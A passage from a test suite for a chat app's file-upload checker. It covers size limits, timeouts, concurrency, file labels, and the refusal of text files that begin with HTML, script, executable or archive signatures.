    expect(page?.checked).toEqual(await checkChatFile("document", "txt", bytes("<html>")));
  });

  it("keeps count of what it holds, whatever limit the thread was given", async () => {
    // Kept parts of 30 MB, in letters of two bytes each, and the file: near what one check may hold.
    const room = new Room(100, "too much");
    room.take(60);
    expect(() => room.take(41)).toThrow("too much");
  });

  it("stopped for taking too long means refused", async () => {
    const answer = await checkInThread("photo", "jpg", jpeg.slice(), null, 0);
    expect(answer?.checked).toMatchObject({
      ok: false,
      message: expect.stringContaining("too complicated"),
    });
  });

  it("two at once, a few wait, and more are asked to try again", async () => {
    const all = await Promise.all(
      Array.from({ length: 12 }, () => checkInThread("photo", "jpg", jpeg.slice())),
    );
    expect(all.filter((a) => a === null)).toHaveLength(6);
    expect(all.filter((a) => a?.checked.ok)).toHaveLength(6);
    expect((await checkInThread("photo", "jpg", jpeg.slice()))?.checked.ok).toBe(true);
  });

  it("runs the check as it is written now: node scripts/build-chat-checker.mjs", async () => {
    expect(readFileSync(OUT, "utf8")).toBe(checkerModule());
  });
});

describe("CSV and text", () => {
  it("takes words, in UTF-8 or as Windows writes them", async () => {
    expect(await ok("document", "csv", bytes("Name,Site\r\nAda,Ikeja"))).toBe(true);
    expect(await ok("document", "txt", new Uint8Array(Buffer.from("\uFEFFẸ káàárọ̀")))).toBe(true);
    expect(await ok("document", "txt", bytes("caf\u00e9"))).toBe(true);
  });
  it.each([
    "<html>",
    " \n<!DOCTYPE html>",
    "hello <script>1</script>",
    "#!/bin/sh",
    "MZ\u0090",
    "PK\u0003\u0004",
    "{\\rtf1",
    "a\u0000b",
    "%PDF-1.7",
    "@echo off",
  ])("refuses %j", async (text) => expect(await ok("document", "txt", bytes(text))).toBe(false));
});

describe("what a message says of a file", () => {
  it("labels each kind", async () => {
    const base = { durationMs: null };
    expect(chatFileLabel({ ...base, kind: "photo", ext: "jpg" })).toBe("Photo");
    expect(chatFileLabel({ kind: "voice", ext: "m4a", durationMs: 42_400 })).toBe(
      "Voice note 0:42",
    );
    expect(chatFileLabel({ ...base, kind: "document", ext: "pdf" })).toBe("PDF document");
    expect(voiceTime(300_000)).toBe("5:00");
  });
  it("reads the database's answer, and nothing half there", async () => {
    expect(readChatFile(null)).toBeNull();
    expect(readChatFile({ id: "a" })).toBeNull();
    expect(
      readChatFile({
        id: "a",
        kind: "photo",
        ext: "jpg",
        bytes: 5,
        small_bytes: 2,
        width: 1,
        height: 1,
      }),
    ).toMatchObject({ bytes: 5, smallBytes: 2, name: null });
  });
});
